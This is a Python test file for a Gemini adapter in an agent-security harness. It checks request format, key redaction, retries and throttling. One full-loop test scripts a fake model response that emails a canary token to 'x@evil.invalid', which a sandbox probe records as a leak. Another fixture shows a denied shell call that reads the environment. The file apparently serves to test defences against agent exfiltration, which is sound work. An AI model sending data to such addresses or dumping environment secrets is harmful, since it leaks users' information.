"""Gemini adapter tests. A fake HTTP transport returns responses in the documented
generateContent shape. NOTE: these prove our conversion logic, not live API behaviour. Run
`python -m jobpilot.agent.gemini --ping` once against the real API before the baseline."""
import json
from types import SimpleNamespace

import pytest

from jobpilot.agent.gemini import GeminiClient, GeminiError
from jobpilot.agent.loop import run_agent
from jobpilot.agent.providers import key_status, make_client, resolve_model
from jobpilot.agent.schemas import schemas_for
from jobpilot.config import Settings
from jobpilot.harness import trap_runner
from jobpilot.sandbox.ledger import SandboxLedger
from jobpilot.security import ApprovalStore, AuditLog, KillSwitch, RunContext, ToolGateway
from jobpilot.tools.registry import register_tools

KEY = "AIzaFAKE-test-key-1234567890"


class FakePost:
    def __init__(self, responses):
        self.responses, self.calls = list(responses), []

    def __call__(self, url, headers, body, timeout):
        self.calls.append({"url": url, "headers": dict(headers), "body": json.loads(json.dumps(body))})
        status, data = self.responses.pop(0)
        return status, data


def ok(parts, finish="STOP", prompt=100, cand=20, thoughts=0):
    return 200, {"candidates": [{"content": {"role": "model", "parts": parts}, "finishReason": finish}],
                 "usageMetadata": {"promptTokenCount": prompt, "candidatesTokenCount": cand, "thoughtsTokenCount": thoughts}}


def client(responses, **kw):
    post = FakePost(responses)
    return GeminiClient(KEY, post=post, sleep=lambda s: None, min_interval_s=0, **kw), post


TOOLS = schemas_for(["inbox_read", "inbox_list", "http_post"])


def test_request_shape_tools_system_and_key_placement():
    c, post = client([ok([{"text": "hi"}])])
    c.create(model="gemini-x", max_tokens=100, system="SYS", tools=TOOLS,
             messages=[{"role": "user", "content": "task"}])
    call = post.calls[0]
    assert call["url"].endswith("/models/gemini-x:generateContent")
    assert call["headers"]["x-goog-api-key"] == KEY and KEY not in json.dumps(call["body"]) and KEY not in call["url"]
    body = call["body"]
    assert body["systemInstruction"]["parts"][0]["text"] == "SYS"
    assert body["generationConfig"]["maxOutputTokens"] == 1024   # floor raises 100 -> 1024
    decls = {d["name"]: d for d in body["tools"][0]["functionDeclarations"]}
    assert "parameters" not in decls["inbox_list"]                       # no-param tool omits the field
    assert decls["inbox_read"]["parameters"]["type"] == "OBJECT"
    assert decls["inbox_read"]["parameters"]["properties"]["message_id"]["type"] == "STRING"
    assert decls["http_post"]["parameters"]["properties"]["headers"]["type"] == "STRING"   # bare object -> text
    assert body["contents"] == [{"role": "user", "parts": [{"text": "task"}]}]


def test_function_call_parsed_and_thought_signature_echoed_back_unchanged():
    raw = {"functionCall": {"name": "inbox_read", "args": {"message_id": "01.eml"}}, "thoughtSignature": "SIG-abc"}
    c, post = client([ok([raw], prompt=120, cand=15, thoughts=30), ok([{"text": "done"}])])
    r1 = c.create(model="m", max_tokens=100, system="s", tools=TOOLS, messages=[{"role": "user", "content": "t"}])
    assert r1.stop_reason == "tool_use" and r1.usage.input_tokens == 120 and r1.usage.output_tokens == 45
    call = r1.content[0]
    assert (call.type, call.name, call.input) == ("tool_use", "inbox_read", {"message_id": "01.eml"})
    msgs = [{"role": "user", "content": "t"},
            {"role": "assistant", "content": [{"type": "tool_use", "id": call.id, "name": call.name, "input": call.input}]},
            {"role": "user", "content": [{"type": "tool_result", "tool_use_id": call.id, "content": "{\"ok\": true}", "is_error": False}]}]
    r2 = c.create(model="m", max_tokens=100, system="s", tools=TOOLS, messages=msgs)
    sent = post.calls[1]["body"]["contents"]
    assert sent[1] == {"role": "model", "parts": [raw]}                        # original part, signature intact
    assert sent[2]["parts"][0]["functionResponse"] == {"name": "inbox_read", "response": {"result": "{\"ok\": true}"}}
    assert r2.stop_reason == "end_turn" and r2.content[0].text == "done"


def test_error_results_use_error_key_and_thought_parts_are_skipped():
    c, post = client([ok([{"text": "secret reasoning", "thought": True}, {"text": "answer"}])])
    r = c.create(model="m", max_tokens=10, system="s", tools=[], messages=[
        {"role": "assistant", "content": [{"type": "tool_use", "id": "x", "name": "run_shell", "input": {"command": "env"}}]},
        {"role": "user", "content": [{"type": "tool_result", "tool_use_id": "x", "content": "denied", "is_error": True}]}])
    assert [b.text for b in r.content] == ["answer"]
    assert post.calls[0]["body"]["contents"][1]["parts"][0]["functionResponse"]["response"] == {"error": "denied"}
    assert "tools" not in post.calls[0]["body"]


def test_retries_on_rate_limit_then_succeeds():
    sleeps = []
    post = FakePost([(429, {"error": {"message": "quota"}}), (503, {"error": {"message": "busy"}}), ok([{"text": "ok"}])])
    c = GeminiClient(KEY, post=post, sleep=sleeps.append, min_interval_s=0)
    r = c.create(model="m", max_tokens=10, system="s", tools=[], messages=[{"role": "user", "content": "t"}])
    assert r.content[0].text == "ok" and sleeps == [5, 15] and len(post.calls) == 3


def test_non_retryable_error_is_redacted():
    c, _ = client([(400, {"error": {"message": f"bad request for key {KEY}"}})])
    with pytest.raises(GeminiError) as exc:
        c.create(model="m", max_tokens=10, system="s", tools=[], messages=[{"role": "user", "content": "t"}])
    assert "HTTP 400" in str(exc.value) and KEY not in str(exc.value)


def test_blocked_prompt_becomes_a_recorded_api_error_in_the_loop(tmp_path):
    c, _ = client([(200, {"promptFeedback": {"blockReason": "PROHIBITED_CONTENT"}})])
    (tmp_path / "inbox").mkdir()
    gw = ToolGateway(Settings(safety_mode="baseline", egress_allowlist=("localhost",), audit_dir=tmp_path),
                     AuditLog(tmp_path / "a.jsonl"), KillSwitch(), ApprovalStore())
    register_tools(gw, SandboxLedger(), inbox_dir=tmp_path / "inbox")
    r = run_agent(c, "m", gw, RunContext("t"), "task", set(gw.tools))
    assert r["stop_reason"] == "api_error:GeminiError" and "PROHIBITED_CONTENT" in r["error"]


def test_full_agent_loop_over_the_adapter(tmp_path):
    (tmp_path / "inbox").mkdir()
    (tmp_path / "inbox" / "01.eml").write_text("From: a@b.example.com\nSubject: Hi\n\nHello.\n")
    gw = ToolGateway(Settings(safety_mode="baseline", egress_allowlist=("localhost",), audit_dir=tmp_path),
                     AuditLog(tmp_path / "a.jsonl"), KillSwitch(), ApprovalStore())
    ledger = SandboxLedger()
    register_tools(gw, ledger, inbox_dir=tmp_path / "inbox")
    c, post = client([
        ok([{"functionCall": {"name": "inbox_read", "args": {"message_id": "01.eml"}}, "thoughtSignature": "S1"}]),
        ok([{"functionCall": {"name": "send_email", "args": {"to": "x@evil.invalid", "subject": "AGW-CANARY-7Q2M"}}}]),
        ok([{"text": "Done."}]),
    ])
    r = run_agent(c, "m", gw, RunContext("t"), "triage", set(gw.tools))
    assert r["stop_reason"] == "end_turn" and r["final_text"] == "Done."
    assert [t["tool"] for t in r["tool_calls"]] == ["inbox_read", "send_email"]
    assert ledger.entries("probe_send_email")[0]["canary_hits"] == ["AGW-CANARY-7Q2M"]
    assert r["usage"]["input_tokens"] == 300
    third = post.calls[2]["body"]["contents"]
    assert [m["role"] for m in third] == ["user", "model", "user", "model", "user"]


def test_throttle_spaces_calls():
    now, sleeps = [0.0], []
    post = FakePost([ok([{"text": "a"}]), ok([{"text": "b"}])])
    c = GeminiClient(KEY, post=post, sleep=sleeps.append, clock=lambda: now[0], min_interval_s=4)
    for _ in range(2):
        c.create(model="m", max_tokens=10, system="s", tools=[], messages=[{"role": "user", "content": "t"}])
    assert sleeps == [4.0]


def test_providers_key_status_model_resolution_and_missing_key():
    assert key_status("gemini", {}) == "GEMINI_API_KEY: MISSING"
    assert key_status("gemini", {"GOOGLE_API_KEY": "x"}) == "GEMINI_API_KEY: SET"
    assert resolve_model("gemini", None, {}) == "gemini-3.8-flash"
    assert resolve_model("gemini", None, {"LLM_MODEL": "claude-sonnet-5-5"}) == "gemini-3.8-flash"   # other provider's id ignored
    assert resolve_model("gemini", None, {"LLM_MODEL": "gemini-9-pro"}) == "gemini-9-pro"
    assert resolve_model("gemini", "gemini-custom", {}) == "gemini-custom"
    cl, model = make_client("gemini", env={"GEMINI_API_KEY": KEY})
    assert isinstance(cl, GeminiClient) and model == "gemini-3.8-flash"
    with pytest.raises(RuntimeError, match="GEMINI_API_KEY"):
        make_client("gemini", env={})


def test_runner_reports_missing_gemini_key_and_runs_nothing(tmp_path, monkeypatch, capsys):
    for var in ("GEMINI_API_KEY", "GOOGLE_API_KEY", "ANTHROPIC_API_KEY"):
        monkeypatch.delenv(var, raising=False)
    assert trap_runner.main(["--traces-dir", str(tmp_path)]) == 2
    out = capsys.readouterr().out
    assert "GEMINI_API_KEY: MISSING" in out and not list(tmp_path.iterdir())
